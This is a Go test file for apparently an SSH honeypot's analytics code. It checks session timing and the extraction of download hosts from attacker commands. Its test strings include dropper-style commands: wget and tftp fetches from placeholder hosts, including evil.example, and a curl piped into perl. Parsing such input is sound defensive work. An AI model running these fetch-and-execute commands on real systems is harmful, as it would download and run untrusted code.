package main

import (
	"encoding/json"
	"testing"
)

func evLine(t *testing.T, ev map[string]string) string {
	t.Helper()
	j, err := json.Marshal(map[string]any{"event": ev})
	if err != nil {
		t.Fatal(err)
	}
	return string(j)
}

func login(t *testing.T, b *brain, addr, at string) {
	b.onShell(evLine(t, map[string]string{"Protocol": "SSH", "Status": "Stateless", "ID": "login" + addr + at, "SourceIp": "198.51.100.7", "RemoteAddr": addr, "User": "root", "Password": "root", "DateTime": at}))
}

func oneOff(t *testing.T, b *brain, id, addr, at, cmd string) {
	b.onShell(evLine(t, map[string]string{"Protocol": "SSH", "Status": "Start", "ID": id, "SourceIp": "198.51.100.7", "RemoteAddr": addr, "User": "root", "Command": cmd, "CommandOutput": "x", "DateTime": at}))
}

func TestOneOffCommandIsASessionOfOneCommand(t *testing.T) {
	b := testBrain(t)
	b.cfg.BanAfterCmds = 99
	login(t, b, "198.51.100.7:4001", "2026-12-20T10:00:00Z")
	oneOff(t, b, "a", "198.51.100.7:4001", "2026-12-20T10:00:14Z", "wget http://203.0.113.5/x.sh")
	b.mu.Lock()
	defer b.mu.Unlock()
	w := b.wk
	if w.Sessions != 1 || len(w.SessionCmds) != 1 || w.SessionCmds[0] != 1 {
		t.Fatalf("sessions %d, commands per session %v", w.Sessions, w.SessionCmds)
	}
	if len(w.SessionSecs) != 1 || w.SessionSecs[0] != 14 || w.Seconds != 14 || w.trap("ssh").Seconds != 14 || b.S.Seconds != 14 {
		t.Fatalf("held: session %v week %v ssh %v total %v", w.SessionSecs, w.Seconds, w.trap("ssh").Seconds, b.S.Seconds)
	}
	if len(w.LastCmds) != 1 || w.Samples["host"]["203.0.113.5"] != 1 {
		t.Fatalf("last %v hosts %v", w.LastCmds, w.Samples["host"])
	}
	if len(b.sessions) != 0 {
		t.Fatal("a one-off command is over when it is logged: nothing to keep open")
	}
}

// Several commands on one connection share its time: each counts from the end of the one before.
func TestOneOffsOnOneConnectionDoNotCountTwice(t *testing.T) {
	b := testBrain(t)
	b.cfg.BanAfterCmds = 99
	login(t, b, "198.51.100.7:4002", "2026-12-20T10:00:00Z")
	oneOff(t, b, "a", "198.51.100.7:4002", "2026-12-20T10:00:10Z", "uptime")
	oneOff(t, b, "b", "198.51.100.7:4002", "2026-12-20T10:00:30Z", "nproc")
	b.mu.Lock()
	defer b.mu.Unlock()
	if b.wk.Seconds != 30 {
		t.Fatalf("the connection lasted 30 s, counted %v", b.wk.Seconds)
	}
}

func TestOneOffWithoutAKnownLoginCountsNoTime(t *testing.T) {
	b := testBrain(t)
	b.cfg.BanAfterCmds = 99
	oneOff(t, b, "a", "198.51.100.7:4003", "2026-12-20T10:00:10Z", "uptime")
	login(t, b, "198.51.100.7:4004", "not a date")
	oneOff(t, b, "b", "198.51.100.7:4004", "2026-12-20T10:00:10Z", "uptime")
	b.mu.Lock()
	defer b.mu.Unlock()
	if b.wk.Seconds != 0 || len(b.wk.SessionCmds) != 2 {
		t.Fatalf("seconds %v, sessions %v", b.wk.Seconds, b.wk.SessionCmds)
	}
}

func TestOneOffDownloadHosts(t *testing.T) {
	b := testBrain(t)
	b.mu.Lock()
	defer b.mu.Unlock()
	b.sampleHosts("cd /tmp; wget http://203.0.113.5; curl -s 'http://203.0.113.6:81/e'|perl; tftp://203.0.113.7/x")
	h := b.wk.Samples["host"]
	if len(h) != 3 || h["203.0.113.5"] != 1 || h["203.0.113.6"] != 1 || h["203.0.113.7"] != 1 {
		t.Fatalf("hosts %v", h)
	}
}

// Droppers often leave out http://; the name of the output file is not a host.
func TestOneOffDownloadHostsWithoutScheme(t *testing.T) {
	b := testBrain(t)
	b.mu.Lock()
	defer b.mu.Unlock()
	b.sampleHosts("wget -O run.sh evil.example/x.sh; curl -o a.sh http://203.0.113.5/a.sh; tftp -g -r m 198.51.100.4; busybox wget 203.0.113.9:8080/b")
	h := b.wk.Samples["host"]
	if len(h) != 4 || h["evil.example"] != 1 || h["203.0.113.5"] != 1 || h["198.51.100.4"] != 1 || h["203.0.113.9"] != 1 {
		t.Fatalf("hosts %v", h)
	}
}
